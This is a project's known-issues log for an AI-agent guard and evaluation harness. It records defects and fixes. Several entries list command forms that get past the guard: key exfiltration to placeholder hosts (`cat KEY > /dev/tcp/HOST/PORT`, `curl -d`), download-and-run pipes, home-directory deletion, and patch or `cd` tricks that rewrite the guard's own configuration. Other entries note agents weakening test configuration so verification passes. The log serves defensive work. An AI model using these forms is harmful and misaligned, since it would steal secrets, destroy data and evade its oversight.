# Known issues

This file records open defects and fixes found during verification. No external tracker write has
been authorized, so the entries are kept here.

- [x] 2026-12-27 — `agentsmith verify` and `scripts/verify.sh` counted a phase as passed when its command ended
  with 0 but had checked nothing. Reproduced with a command that printed "Ran 0 tests": "all verification phases
  passed". A phase can now say how many results it must show (`# at least 20 results: PATTERN`, see
  `docs/03-verify-means-evidence.md`); with fewer it is `not-proven`, exit 3. The new tests failed before and pass
  after.

- [ ] 2026-12-27 — Limits of that fix. It works only where the line is written: nothing warns about a phase that
  prints "Ran 0 tests" and has no such line, `verify discover` does not propose one, and this repository's own
  `.harness/verify.conf` has none yet, because `scripts/verify.sh` cannot count and refuses such a phase. Fix
  direction: let the release steps and the workflow use `agentsmith verify`, then add the lines here.

- [x] 2026-12-27 — `agentsmith ci watch` said `green` when every registered run had passed, also when a workflow
  that should have run never started. `--require NAME` now ends as `required-missing` (exit 19) in that case. The
  new tests failed before and pass after.

- [x] 2026-12-26 — Fixed in `v0.11.1`. In an autonomous run, the maker could change files that decide which tests
  run: the `test` script in `package.json`, a `Makefile`, pytest settings, or a new `pytest.ini` or `conftest.py`.
  The verify command could then pass without the existing tests. The checker and the merge by a person still stood
  behind it. The controller now refuses such a change unless the operator lists the file in
  `verify.editable_config`.

- [ ] 2026-12-26 — Known limits of that fix. The controller does not follow a chain: a file that a protected
  script starts in turn, and a script named after a `cd` in the verify command, are not protected. A runner whose
  configuration file is not in the list is not protected either. These forms in a verify command are not read:
  - `node --require ./setup.js scripts/t.js` and `uv run --with ruff python tools/check.py`;
  - `python3 -mtools.check`, `python3 -um tools.check` and `pytest -cci/unit.ini`;
  - `bash "$(pwd)/scripts/ci.sh"`, and a script reached through two linked folders in a row;
  - on macOS and Windows, a script name in other upper or lower case than the file.

  Fix direction: list such files in `verify.protected_paths`; add a form when a real project uses it.

- [ ] 2026-12-26 — Found in review of that fix: some ordinary changes are refused until the operator lists the file
  in `verify.editable_config`. A new crate in an explicit `[workspace] members` list in `Cargo.toml` is the most
  likely one. The others are source files that the verify command names, as in `bun build src/index.ts`,
  `npx rollup src/index.js`, `bandit src/app.py`, `pytest --cov=src/app.py` or `node src/index.js --help`. A run
  with many changed package files is also slow: 60 files in each of 40 commits took 45 seconds. Fix direction:
  accept an added workspace member, and read the files with one `git cat-file --batch`.

- [ ] 2026-12-26 — Found in review: the `hook-command` check of `agentsmith audit plugin` knows common spellings
  only. These pass: `curl -d "$(< KEY)"`; `$(... | base64 -d)` as the command itself; `Start-Process -Verb RunAs`
  and `osascript` with administrator privileges; Python that posts `open(KEY)`; a download with `httpx`;
  `uv run python -c`; PHP `eval(file_get_contents(URL))`; and PowerShell that decodes into a variable, or into
  `[scriptblock]::Create`, and runs that. These pass too:
  - `irm URL -Method Post -Body (Get-Content KEY)`;
  - `powershell Remove-Item -Recurse -Force $HOME`, without quotes and without `-Command`;
  - `Get-ChildItem $HOME | Remove-Item -Recurse -Force`;
  - `iex` with `FromBase64String` inside `if (...) { }`;
  - `scp KEY h:`, because a host name of one letter reads as a Windows drive;
  - `sftp HOST < KEY` and `cat KEY > /dev/tcp/HOST/PORT`;
  - `echo ~ | xargs rm -rf` and `base64 -d | xargs sh -c`.

  Fix direction: add a form when it is seen in a real plugin. The check is no sandbox.

- [ ] 2026-12-26 — Found in review: `package-unpinned` stops `npx --version` and `uvx --version`, although they run
  no package. `v0.10.0` does the same, also inside `sh -c`, `cmd /c` and `powershell -c`. Fix direction: in
  `config_audit._unpinned`, accept a launcher whose only argument is `--version` or `--help`.

- [ ] 2026-12-26 — Found in review: `package-unpinned` misses `cmd /c start /b npx a`, because `start` is read as
  the program. It also misses `npx b` in a nested command line that is one argument of the outer `cmd`, such as
  `"args": ["/c", "cmd", "/c", "echo a & npx b"]`. Fix direction: read the program after `start` and its options,
  and keep an argument with spaces as one quoted word for the inner `cmd`.

- [ ] 2026-12-26 — Not tested on Windows: whether a client starts a pack connector whose `command` is `npx` there. A
  pack may not use the `cmd /c` wrapper. The Claude Code [MCP page](https://code.claude.com/docs/en/mcp) asks for no
  wrapper (read on 2026-12-26), and the Claude Code [changelog](https://code.claude.com/docs/en/changelog) says that
  its warning "Windows requires 'cmd /c' wrapper" was a false positive and was removed. Fix direction: start one
  such connector on native Windows in Claude Code and in Codex.

- [ ] 2026-12-26 — Found while testing `cmd /c`: `agentsmith audit` and `audit-config` miss a launcher or a shell
  that an MCP server or hook names by an unquoted Windows path, such as `"command": "C:\\nodejs\\npx.cmd"`. The
  path loses its backslashes when it is joined with `args`, so `package-unpinned` and `download-execute` do not
  see the program. `npx`, `npx.cmd`, `cmd.exe` and paths with `/` are read. Fix direction: quote a `command`
  that is a drive path before the join.

- [ ] 2026-12-26 — Found in review: `package-unpinned` misses two rarer `cmd` forms: a launcher on a network path,
  `cmd /c "\\srv\my share\npx.cmd a"`, and `cmd /c "call npx a"`. Fix direction: read a quoted network path like a
  drive path, and read the program after `call`.

- [ ] 2026-12-26 — Found in review: `audit-config` misses a download that a Windows path with spaces starts, such as
  `"args": ["/c", "C:\\Program Files\\curl\\curl.exe https://x.example/a | sh"]`. With plain `curl` it is found, and
  `audit plugin` finds both in a hook. Fix direction: give `_download_execute` the second reading that
  `package-unpinned` already uses for such a path.

- [ ] 2026-12-26 — Found in review: `download-execute` also stops a command that downloads a file and then runs a
  program that does not use it, such as `cmd /c "curl -s http://localhost:3000/x -o x.json & python check.py"` or
  the same with `Invoke-WebRequest … -OutFile` in PowerShell. Fix direction: in `config_audit._download_execute`,
  compare the file that the download writes with the file that the later program runs.

- [x] 2026-12-26 — Found on hosted macOS in PR #132: `test_reading_a_trial_runs_no_command_that_the_trial_configured`
  failed once, because `git commit` had started maintenance in the background and its `maintenance.lock`
  disappeared while the test copied `.git`. Fixed in the test. The runner already switched maintenance off
  in the repositories of a trial.

- [x] 2026-12-26 — Found with the standalone programs 0.9.2 and 0.10.0: after an `install` into a project,
  `doctor` reported `required-runtime-payload-missing` for `.agentsmith/agentsmith.py` and every other runtime
  file, and `doctor --strict` failed. A standalone install never writes these files, because the program is
  the runtime. Fixed: there `doctor` asks only for the files that the install writes, which are the
  autonomous-run files of the software-dev profile and the files of an active guard.

- [x] 2026-12-26 — Found in review with the built standalone program: a pack check that uses `{python}` ended
  with exit 2, "unrecognized arguments". `{python}` was `sys.executable`, and in the standalone build that is
  `agentsmith` itself. No release had `{python}`. Fixed: there it is the first Python on `PATH` that starts,
  `requires.python` checks that one, and without one the phase fails before it starts. Every standalone build
  now installs and runs a small pack before it is packaged.

- [x] 2026-12-26 — Found while fixing the one above, and in every standalone release so far: the default Claude
  status line of a standalone install called `agentsmith` with a Python file, so it printed an error instead
  of a status line. Fixed: it uses a Python from `PATH`; without one the install leaves the status line out
  and says so. To repair an existing installation, run the install again with the new version.

- [x] 2026-12-26 — Found by reading for the same fault: in the standalone build `update apply` for a project that
  has its own copy of AgentSmith, and `graph start`, `resume` and `integrate`, started AgentSmith's Python
  files with `agentsmith` itself and could not work. Fixed: they refuse at once and name the way that works.

- [ ] 2026-12-26 — Found while testing the 0.11.1 download: `agentsmith doctor` prints five `skill-path-missing`
  warnings in a project that the standalone app installed with skills. The skills `handoff`, `harness-doctor`,
  `new-feedback`, `new-research` and `verify` name `.agentsmith/agentsmith`, which that app does not write. The
  advice to run the install again does not help. 0.11.0 does the same, and `doctor --strict` still passes. Fix
  direction: let the skills name `agentsmith` on the `PATH` in a standalone install, or skip this path there.

- [ ] 2026-12-26 — Found by reading, then run: the `autonomous-run` and `wayfinder` skills call
  `.agentsmith/autonomous-run.py`. A standalone install copies this file for the software-dev profile, but not
  the modules it imports, so it stops with `ModuleNotFoundError: No module named 'native_launcher'`.
  Autonomous runs need an install from source. The skills do not say so. Fix direction: leave these skills out of a
  standalone install, or let them name the source route.

- [x] 2026-12-26 — Found in a live run: `agentsmith evaluate` passed its own standard input on to the client.
  `codex exec` reads that input to its end, so a run started from a background shell hung without output
  until the time limit. Fixed: clients, their version check and the graders' programs get an empty input.

- [x] 2026-12-26 — Found in a live run: when a client that had printed something ran out of time,
  `agentsmith evaluate` stopped with a TypeError and lost the rest of the run, because Python returns that
  output as bytes. Fixed: the trial is recorded with exit status 124 and "client timeout", and the run goes on.

- [x] 2026-12-26 — Found while fixing the two above: a trial that ran out of time counted as 0 USD or 0 tokens,
  because a client reports its usage at the end, so a run could spend more than its budget says. Also, only
  the client was stopped: a command that it had started went on and could change the repository while it was
  graded. Fixed: when a client ends without a usage report, whatever its exit code, an equal share of the
  remaining budget counts as spent (`budget_counted` in the record), and after two such trials in a row the
  run of that client stops with an error. The client's commands are ended with it, also those in a process
  group of their own. A limit that is left: the share is an estimate. Each trial without a usage report can
  have spent more than its share, and such trials that do not follow each other do not stop the run.

- [x] 2026-12-26 — Found in review: a client has its own session since the fix above, so closing the terminal or
  stopping the runner left a paid client running without a time limit. Fixed: `agentsmith evaluate` ends its
  client on SIGTERM and SIGHUP and exits with 128 plus the signal number. An autonomous run handled only
  SIGTERM and now handles SIGHUP too. A run started with `nohup` still ignores SIGHUP. SIGKILL cannot be
  handled, so a runner that is killed with it still leaves its client.

- [x] 2026-12-26 — Found in review: a second Ctrl-C while the first one was still ending the client broke the
  cleanup off and left the client or its commands running, in `agentsmith evaluate` and in autonomous runs.
  Fixed: Ctrl-C is held during that cleanup, which has time limits, and is delivered after it.

- [x] 2026-12-26 — Found in review: `evaluate --compare --gate` could say "pass" when a scenario had no record in
  both arms, for example after a run that stopped early. Fixed for records of runner version 9: they name the
  planned scenarios, and a missing one gives `insufficient`. Older records do not name them, so the output
  says `planned=not recorded` and a person has to count.

- [ ] 2026-12-26 — Found in review: some commands of a client can outlive it. On macOS and Linux, a command that
  left the client's session and whose parent had already ended is not found. A client that ends normally can
  leave a background command, which is not ended before grading. An autonomous run ends only the process
  group of a role, so a command in a group of its own goes on. On Windows, `taskkill /T` follows parent
  process numbers: it misses a command whose parent has ended, and because Windows can reuse a number, it
  could end a process that does not belong to the client. Fix direction for Windows: start the client in a
  Job Object, as `windows_verifier_sandbox.py` does.

- [ ] 2026-12-26 — Found in review: the grader of the scenario `rate-change-quote` (`evaluations/sheets`) does
  not check the cells B5 and B6 of the sheet Summary. `totals_follow` checks B2 to B4 and B7, so a workbook
  whose subtotal or discount formula was rewritten wrongly, with the net amount still right, can pass. Not changed yet: this grader is fixed
  for a comparison that is running, and a change would make its results unequal. Later work: check both cells
  like the others, with a wrong workbook for each as the failing test, and grade the kept results again.

- [x] 2026-12-26 — Found in review: when Git could not read a trial's repository, `agentsmith evaluate` took the
  empty answer as "nothing found". A key that was committed and then removed was missed in
  `api-key-stays-untracked` and `secret-exposure` when `.git` was a file that names another folder, or used
  the reftable or sha256 format; `destructive-git` reported harm that had not happened for the first two.
  Fixed: the runner follows such a file, reads linked worktrees, and takes over both formats. A read that
  still fails now fails the trial with its reason in `failure_details` and `git_unread` in the record. What
  Git, or a search of the files, does show counts all the same, so harm stays visible when `.git` is broken
  afterwards. In `destructive-git` work or history that is lost in a broken or deleted `.git` is harm, and so
  is a history rewritten with new commit ids, which a change to sha256 is. `--compare --gate` gives
  `insufficient` for a client with such a trial until a person has looked at it. Git calls have a time limit,
  because a pipe in the Git folder held the runner for ever.

- [x] 2026-12-26 — Found in review: the `.patch` that `agentsmith evaluate` keeps of a trial was empty, without a
  note, for a file that the client had marked with `git update-index --assume-unchanged` or
  `--skip-worktree`. Verdicts did not depend on it. Fixed: the patch starts from an emptied index.

- [x] 2026-12-26 — Found in review, reproduced on macOS: after a trial, `agentsmith evaluate` read the trial's
  repository with Git, and Git ran commands that the trial's own files name: a `filter` or `textconv` from
  `.git/config`, `core.fsmonitor`, a hook, or the same in a repository inside it. The client works in a
  sandbox, but these reads run outside it, so a client could have run a command with the rights of the
  person who started the evaluation. No trial is known to have done it. Fixed: the runner reads each
  trial through a Git folder of its own, with new configuration and no hooks. A scenario's own verifier
  (`tests/grade.py`) that calls Git on the trial still has to take the same care.

- [x] 2026-12-26 — Found in review: `scripts/verify.sh` skipped the last line of `.harness/verify.conf` when the
  file did not end with a line end, so a failing last phase did not run and the script passed.
  `agentsmith verify` reads that line. Fixed in the script, with a test for both.

- [x] 2026-12-26 — Found in review: `agentsmith evaluate` threw away what a project's own verifier printed, so
  no record showed why a trial failed or that its grader could not read the result. It is now kept as
  `grader.txt` beside the other raw logs of the trial.

- [x] 2026-12-25 — Found in the records of the data pack gate: in Codex's command sandbox `agentsmith verify`
  stopped with a Python traceback, "Operation not permitted: .git/agentsmith-verify.lock". That sandbox lets
  commands write to the project but keeps `.git` read-only, so the lock could not be created. Agents then
  ran verify in a temporary copy, or not at all. Fixed: verify says that the folder is not writable and holds
  `.harness/verify.lock` instead. Every gate, also `scripts/verify.sh`, looks at both places.

- [x] 2026-12-25 — Found while building a pack whose phase runs `check xlsx`: `agentsmith verify` counted
  exit code 3 ("incomplete", nothing wrong found but not proven) as a failed phase, like exit code 1. In the
  command sandboxes of Claude Code and Codex LibreOffice does not start, so such a phase could never pass
  there, and an agent might look for a fault that does not exist. Fixed: a pack's `[[verify]]` entry can
  declare `not_proven = 3`. Verify then reports the phase as not proven, goes on, and ends with exit 3,
  never as passed. Without the declaration exit 3 is still a failure.

- [x] 2026-12-25 — Found while installing a pack into a project with the default `verify.conf`: `agentsmith
  verify` stopped at the default phase `unwired`, which always fails, so the phases a pack adds never ran
  until someone replaced it, and `install --pack` did not say so. The trial repositories of `evaluate --pack`
  had the same placeholder in the data pack gate of 2026-12-23 (see the note in its results). Fixed: the
  pack's phases run first and are reported, the run still ends as failed, and the install says so.

- [ ] 2026-12-26 — Found in review: for OpenClaw and Hermes, `find ~/.hermes -type f -exec tee {} \;` is
  allowed, although `tee` empties or overwrites every file that find names. The check of `find -exec` knows a
  list of programs that write, and `tee` is not on it. Fix direction: add `tee` to that list in
  `guard_core.py`, and test it against everyday commands that end in `| tee log.txt`.

- [ ] 2026-12-26 — Found in review: `find . ! -name '.env*' -exec grep x {} +` is blocked, although it leaves
  the `.env` files out. The cause is the one of `find . -name .env -print` below: the guard takes the `.` for
  the shell command that reads a script. `find src ! -name '.env*' -exec grep x {} +` passes. Fix direction:
  the same as for that entry.

- [ ] 2026-12-26 — Found in a run with OpenClaw 2026.12.20: the install refuses a new workspace and says "Start
  OpenClaw once". After `openclaw setup --baseline` and one `openclaw agent --local` run the workspace still
  has no `AGENTS.md`, so the install refuses again. Fix direction: find out which start writes the first
  files, and name that one in the message.

- [x] 2026-12-26 — Found in review: after `mv ~/.hermes ~/new-hermes`, the error of install and doctor named
  steps that left the plugin and the config block in the new folder, and a new install failed there. An
  uninstall with the old path ended with exit code 0 although it had removed nothing in the new folder, and
  `agentsmith doctor --agent openclaw --strict` said that all was well while neither guard protected the
  new folder. OpenClaw had the same defect. Not in a release. Fixed: install and uninstall stop and print
  the commands in the order that works, and doctor warns for both assistants
  (`scripts/test-assistants.py`, `MovedHomeTests`). A second review found that the set-up of OpenClaw writes
  its workspace as a full path, so the last command still failed after a move. The steps now name the
  settings in `openclaw.json` to change.

- [x] 2026-12-26 — Found in review: the guard missed a file header with spaces in front of it in a Codex
  patch. Codex trims the line before it reads it, so a patch with one harmless header and one indented
  `*** Update File: .codex/config.toml` could change a file the guard protects, or a file outside the
  project (reproduced with the patch program of Codex 0.180.0). Affected: Codex in v0.8.0, v0.9.0 and
  v0.9.1. Fixed: the guard reads headers as Codex does. After an update header only the end of a line is
  trimmed, so an indented header there is a line of the file and passes; anywhere else both ends are. A
  patch with an unknown `***` line is refused (`scripts/test-guard.py`, vectors `codex-patch-*`).

- [x] 2026-12-26 — Found in review: the guard did not read a Codex patch that runs through the shell.
  `apply_patch '<patch>'`, `cat <<'EOF' | apply_patch` and `apply_patch <<'EOF' && echo done` could change
  a protected file or a file outside the project. Affected: v0.8.0 to v0.9.1. Fixed: the shell check uses
  the same patch reader as the tool, from the folder a `cd` leads to. It also finds the patch in a
  variable, in a file the same command writes, and in `bash -c 'apply_patch "$0"' '<patch>'`
  (`scripts/test-guard.py`, `tests/fixtures/guard/everyday.json`).

- [x] 2026-12-26 — Found in review: the guard did not read a diff given to `patch` or `git apply`, so
  `git apply <<'EOF'` with a diff on `.claude/settings.json` was allowed. Affected: v0.8.0 to v0.9.1.
  Fixed: the names in `---`, `+++`, `diff --git`, `Index:`, rename and copy lines are checked, with `-p`,
  `-d`, `--directory` and a file name given to `patch`. A second review found that a hunk header in front of
  the diff still hid it, and that `--check --apply`, `--dir=` and a here-document after `( )`, `{ }` or `fi`
  were not read; that was fixed before the release. After that, the reader was compared with Apple `patch`
  2.0 and `git apply` in about 48,000 runs on random diffs, with such headers and mail text mixed in. About
  20,000 runs changed a file. The reader missed a file in two of them, both with Apple `patch`: a stray hunk
  header came first, and a damaged diff followed it. That case is still open. GNU `patch` was not run. The forms that still pass are in `hooks/README.md`.

- [x] 2026-12-26 — Found in review: in Claude Code, a Grep with `glob: ".env"`, an Artifact upload
  (`file_path`, `file_paths`) and a Projects upload (`local_path`) of a secret file were allowed, and so was
  Artifact `out_dir` in a protected folder or outside the project. Affected: v0.8.0 to v0.9.1. Fixed: the
  first three count as reads and `out_dir` as a write (field names from `sdk-tools.d.ts` of the Claude
  Agent SDK, read 2026-12-26; vectors `claude-grep-glob-*`, `claude-artifact-*`, `claude-projects-*`).

- [x] 2026-12-26 — Found while building the patch reader: the guard joined every line that ends in a
  backslash with the next one, also in a comment, in single quotes and in a here-document with a quoted
  delimiter, where the shell does not. The command after `# note \` or after a here-document whose last
  line ends in a backslash was not checked. Affected: v0.8.0 to v0.9.1. Fixed: lines are joined where the
  shell joins them (`tests/fixtures/guard/everyday.json`). With Windows line ends (backslash, CR, LF) the
  shells of macOS and Linux do not join, but the source of Git Bash on Windows drops the CR, so such a
  command is checked in both readings.

- [x] 2026-12-26 — Found in the check for v0.9.1: `scripts/test-evaluate.py` failed now and then with
  "Directory not empty: .git/objects". Git started its maintenance in the background after a commit and
  still wrote while the test removed the trial repository. Fixed: `evaluate.py` turns `maintenance.auto`
  and `gc.auto` off in the repositories it makes (`scripts/test-evaluate.py`).

- [x] 2026-12-26 — Found in review: `find .claude -delete` and `find .claude -type f -exec rm {} +` were
  allowed in Claude Code and Codex, while `rm -rf .claude` was blocked. The same held for `.codex` and
  `.agentsmith`, for `find . -name settings.json -delete`, and after a `cd`. The words `\(`, `\)` and `\;` also
  cut a find into separate commands, so what followed them was not read. Affected: v0.8.0 to v0.9.1. Fixed:
  the guard works out whether the tests of a find can match a protected file. Compared with the find of
  macOS on random commands in a throwaway folder; the misses were broad finds from the project folder, such as
  `find . -type f -mtime +30 -delete`, which still pass (`hooks/README.md`). GNU find was not run.

- [ ] 2026-12-26 — Found in review: in Codex, `write_stdin` types text into a shell that is already open,
  and Codex sends no hook for it. A command given that way is not checked, in every version with the guard.
  Not fixable in the guard: it needs a hook from Codex. `hooks/README.md` lists it with the forms that pass.

- [ ] 2026-12-25 — `test_parallel_roots_and_dependent_checkpoint` failed once on Windows in CI (PR #125,
  run `51837058848`, job "work-graph lifecycle"). The graph controller process ended with exit code
  3221225477 (0xC0000005, a Windows access violation) while the third child was at `checking`, after that
  child's verifier had passed. No Python error was printed, so the cause is unknown. The commit changed
  two documentation files only; the same job had passed on the commit before it. The line "Failed to
  find real location of ... python.exe" also appears for the children that passed, so it does not
  explain the crash by itself. The job turns on Python's crash trace, but this step's environment
  dropped the setting. It now keeps it (`environment()` in `scripts/work-graph-release-evidence.py`), so
  a second crash leaves a stack trace. Still open until the cause is known.

- [x] 2026-12-25 — Found while reading the Agent Plugins 1.1.0 specification: `agentsmith audit
  plugin` knows only version 1.0.0, so it reports a valid 1.1.0 plugin as failing ("$schema must be
  .../1.0.0/plugin.schema.json") and does not look at the `hooks.json` that 1.1.0 adds. Fixed
  on 2026-12-26: both versions are accepted, `mcp.json` and `hooks.json` must name the version that
  `plugin.json` names, and hook commands are checked like the hooks of a Claude plugin. A backslash path
  that leaves the plugin (`./a\..\..\x`) is now found too.


- [ ] 2026-12-25 — Found in review: two forms of a write to a protected file that the guard allows, and one
  harmless form it blocks. (1) On Windows, a Git Bash drive path to a file that is protected only by its
  full path, such as `rm /d/cx/hooks.json` when `CODEX_HOME` is `D:\cx`; `rm D:/cx/hooks.json` is blocked.
  Files in `.claude`, `.codex` and `.agentsmith` are not affected. (2) `cd .claude && copy C:\x\settings.json .`
  is allowed, but the same command with `cp` is blocked. (3) `copy` with a protected file as its source, such
  as a backup of `settings.json`, is blocked although it changes nothing there. v0.9.0 does the same in all
  three. Fix direction: read `/d/...` as `D:/...` on Windows, and give `copy` the rules of `cp`.

- [ ] 2026-12-25 — Found when CI was started by hand for a release branch: the `native work-graph lifecycle`
  jobs fail on all three systems. They run only on `workflow_dispatch` and last ran in September 2026. The
  recorder refuses a phase with skipped tests, and the suite now skips tests on every system. On Windows
  `test_verification_policy_and_baseline_tests_cannot_be_weakened` fails too, at the comparison of a file
  hash. No pull request and no release depends on these jobs. Fix direction: let the recorder name the
  skipped tests it accepts, and find out whether line endings change the hash on Windows.

- [x] 2026-12-25 — Found in review: two ways an install damaged or lost the person's text in a rules file.
  (1) A backslash in the operator bio (`C:\Users\user`) stopped every later install or `profiles switch`
  with a Python error, or put a second copy of the block inside the first, because the new block was
  used as a regular-expression replacement. Affected: v0.2.0 to v0.9.0. (2) `install --uninstall` on a
  file whose end marker was gone cut the text at a wrong place and could write part of it twice.
  Affected: v0.5.0 to v0.9.0; the backup next to the file holds the original. Fixed: the block is put
  in as plain text, and an uninstall refuses a damaged block, names the file, and removes nothing
  (`scripts/test-first-verified-loop-contracts.py`).

- [x] 2026-12-25 — Found in review: the guard read a relative path from the folder the call started in,
  also after a `cd` in the same command. `cd .claude && echo x > settings.json`, `D=.claude; echo x >
  $D/settings.json` and `cd ~/.ssh && cat config` were allowed, so a session could rewrite its own hook
  configuration or guard policy, or read a key folder. Affected: every client in v0.8.0 and v0.9.0,
  the two releases with the guard. `update` keeps the old guard; run `install --with-guard` again to
  get the fixed one. Fixed: guard-integrity and secret-exposure follow `cd`, `pushd`, `popd`, `( )`
  and the variables the text sets. After a `cd` to a folder the text does not name (`cd "$DIR"`), only
  names that belong to the guard are denied, so `cd "$DIR" && echo x > settings.json` is still allowed.
  Over 400 everyday commands that v0.9.0 allows are kept as a test and stay allowed
  (`scripts/test-guard.py`, `tests/fixtures/guard/everyday.json`). The guard stays a filter for
  mistakes, not a sandbox: a path that the text does not spell out (`ls | xargs rm`, an array, a script
  argument), a writer the guard does not know (`curl -o`, `tar -x`), and `cd ~/.ssh && grep -r x .`
  still pass. `hooks/README.md` lists more forms that pass.

- [ ] 2026-12-25 — Found in review: the guard has no limit on the time it needs for one command. Some
  texts of 1,000,000 characters take longer than the hook's timeout of 30 seconds, and Codex lets a
  call through when its hook fails. Measured on a laptop: `sudo ` repeated, 0.7 s for 100,000
  characters, 3.1 s for 300,000 and 34 s for 1,000,000; `xargs ` repeated, 0.5, 2.2 and 23 s; one path
  of `a/` repeated, 0.3, 2.1 and 24 s. v0.9.0 needs the same time for the first two at 300,000. No
  everyday command comes near this length. Not changed: a limit has to choose between blocking a long
  command and letting it pass unread.

- [x] 2026-12-25 — Found in review: the guard in v0.8.0 and v0.9.0 took a long time for commands with many
  piped groups, or with one very long path. `(a)|` repeated took more than 45 s for 100,000 characters,
  `{ a; } | b;` 9,000 times 4 s, and a path of `$A/` repeated 21 s for 300,000 characters. Each pipe went
  over all earlier commands again, and each part of a path copied the rest of the path. Fixed: now 0.4,
  0.8 and 1.7 s (`scripts/test-guard.py`, `FollowingCostTests`).

- [x] 2026-12-25 — `check xlsx` in v0.8.0 could make LibreOffice contact a server named in a workbook. Fixed in
  v0.9.0. Until you have v0.9.0, do not run `check xlsx` on files you do not trust. (In v0.8.0,
  `agentsmith check --help` and the docs list the command.) Found in review and reproduced with a local listener, in two steps.
  First, LibreOffice loads linked pictures when it opens a workbook, and the check did not look for them. Now a
  workbook with any relationship out of the package is not recalculated, unless only hyperlinks use it.
  Second, LibreOffice chose the file format itself, so a file that also reads as a web page or a Word
  document could still contact a server, or make LibreOffice read a local file. Now LibreOffice must read the
  copy as a workbook, and the check refuses a file that does not start as a ZIP archive or that names
  its main part in an unclear way. LibreOffice also gets a proxy that does not exist, and on macOS
  runs without network.

- [x] 2026-12-25 — Found in review of the office checks. Fixed, each with a test that failed first:
  `check xlsx` missed amounts stored as text when the total was filled across or down, and stopped reading
  totals at 100,000 columns without saying so; it failed a correct workbook whose column heading is a
  year stored as text; a secret that was cut in half when a message was shortened passed the redactor; small
  crafted files kept the checks busy for up to a minute; and `check docx` and `check pptx` failed linked
  pictures that also have a stored copy in the older VML form, and sentences such as "Click to add a
  user to the group". A docx or pptx could also name a clean part under a made-up type, which was then checked
  in place of the real document; such a package is now refused.

- [x] 2026-12-25 — Found in review: `check docx` and `check pptx` skipped a header, footer, note, comment or
  diagram part without a word when the file named it but did not hold it, when its name was written with
  percent codes (`header%31.xml` for `header1.xml`), or when two entries shared one id. A `TODO` in such a part
  passed. Fixed: the percent codes are read, a missing part makes the result incomplete, and an id used
  twice is refused.

- [ ] 2026-12-25 — Found in review: `check xlsx` fails a correct workbook when years stored as text are row labels
  inside a totalled block, for example `SUM(A1:B3)` with `2024` and `2025` as text in column A. Only the first
  filled cell of a range counts as a heading. `--allow text-number` accepts it, but then accepts real
  amounts stored as text too. Fix direction: treat a column of years beside numbers as labels.

- [ ] 2026-12-25 — Found in review: a crafted workbook with 1,000 ranges in one formula, filled over 25,000 rows,
  kept `check xlsx` busy for 29 seconds and used 620 MB before it ended as incomplete. Fix direction: count the
  ranges of the whole filled group against the limit before working them out.

- [x] 2026-12-25 — Found while fixing the missing parts: `check xlsx` passed a workbook whose text cells point to a
  shared strings part that is missing, damaged or too short, so an amount stored as text was not found. v0.8.0
  and v0.9.0 have the same gap (confirmed on both with a missing part). Fixed: the result is incomplete, with the
  first such cell reported as `part-not-read`.

- [x] 2026-12-25 — Found in review: `check xlsx` read the first shared strings table it met, also one with a
  made-up type, while LibreOffice shows the text of the real one. The checks trusted types in other places
  too: a sheet with an unknown type, or with no part at all, was skipped without a word; a made-up part
  could mark open comments in a docx as resolved; and a linked picture typed as a hyperlink passed. With a
  table that is missing or too short, the index in a cell was also taken for its text and reported as an amount.
  Fixed: only the standard types count, more than one such part is refused, every sheet is read, a linked
  picture is reported whatever its type, and an index is never taken for text.

- [ ] 2026-12-25 — Found by running `check xlsx` on real workbooks: LibreOffice counts `TRUE` as 1 in
  `SUBTOTAL(109, Table[Column])` over a column of logical values, and Excel skips it, so a correct
  workbook gets a `stale-value` finding. One of 98 real workbooks with formulas showed it.
  `docs/35-data-checks.md` says to confirm such a finding in Excel; `--allow stale-value` accepts it.
  Fix direction: find logical values inside a totalled range and report the difference as not verified.

- [x] 2026-12-25 — Found by running `check xlsx` on real workbooks: three
  differences between programs were reported as mistakes. LibreOffice returns some logical results as
  1 and 0; a reference to an empty cell is stored as an empty text by Google Sheets and as 0 by
  LibreOffice; and a newer function stored without its `_xlfn.` prefix cannot be computed by
  LibreOffice, so every cell that read it failed. The check also passed a total that left out an
  amount stored as text. Fixed: the first two compare as equal, the third makes the result
  incomplete, and the text amount fails the check as `text-number`.

- [x] 2026-12-25 — Found while building the plugin export, by starting a test MCP server with Codex
  0.180.0: `install --pack` wrote a connector's `env = { LEDGER_TOKEN = "${LEDGER_TOKEN}" }` into
  `.codex/config.toml` as it stood. Codex expands no `${NAME}`, so the server got that text as its
  token. The same block used `headers` and `type`, which Codex does not have, so a remote
  connector lost its headers. Fixed: references go into `env_vars`, `bearer_token_env_var` and
  `env_http_headers`, and plain headers into `http_headers`. A pack that Codex cannot take
  correctly (a renamed or partial reference, one in the command, arguments or address, or the sse
  transport) is refused when Codex is selected (`scripts/test-packs.py`). Packs were not yet in a
  release.

- [x] 2026-12-25 — The Windows compatibility job in CI was cancelled at its 45-minute cap in PR #123,
  with no test failing: the job took 33-43 minutes on earlier runs, and this runner was slower.
  Fixed: its four longest suites (updater, evaluation, evaluation scenarios, factory) run in a
  parallel job, `long suites (windows-latest)`. The required aggregate check fails when that job
  fails, and a test compares the suites skipped in one job with the suites run in the other
  (`scripts/test-work-graph-release-evidence.py`).

- [x] 2026-12-25 — `test_fake_native_run_emits_passing_schema_v4_records_for_all_scenarios` timed out
  on a slow Windows runner in PR #123: it runs 18 trials in one call with a 60-second limit. Each trial
  installs AgentSmith, and an install now writes 90 runtime files instead of 36, because the copy
  holds the bundled rules, profiles and skills. Fixed: this call may take 240 seconds
  (`scripts/test-evaluate.py`).

- [x] 2026-12-25 — Found in the real Hermes 1.1.1 run: Hermes replaces a whole `AGENTS.md` with a
  "blocked" note when an HTML comment in it holds the word "system", "secret", "hidden", "ignore" or
  "override". A comment in `core/60-evolving-the-harness.md` held "system", so Hermes read none of the
  rules in a project that was installed for coding agents. Fixed: the comment is reworded, and a test
  installs every profile in both tiers and looks for such a comment (`scripts/test-assistants.py`,
  `test_no_project_install_trips_that_filter`). A project keeps the old comment until its next
  install.

- [ ] 2026-12-25 — Found while writing guard vectors for the assistants: `secret-exposure` blocks a read
  of a file in `~/.ssh/`, but not a search over the folder itself (`grep -r x ~/.ssh`, `rg x ~/.aws`, or
  Claude Code's `Grep` tool with that folder as its path). All clients are affected. Hermes's
  `search_files` and OpenClaw's search tools are judged as a read of the files below the folder since
  2026-12-26. Fix direction: treat a recursive read in a shell command, and in `Grep`, the same way.

- [ ] 2026-12-26 — Found in review: an archive of a folder that holds secrets passes the guard
  (`tar czf x.tgz ~/.hermes`), while `cp -R ~/.hermes x` is blocked. Fix direction: read the operands of
  `tar`, `zip` and similar tools as folders that are copied.

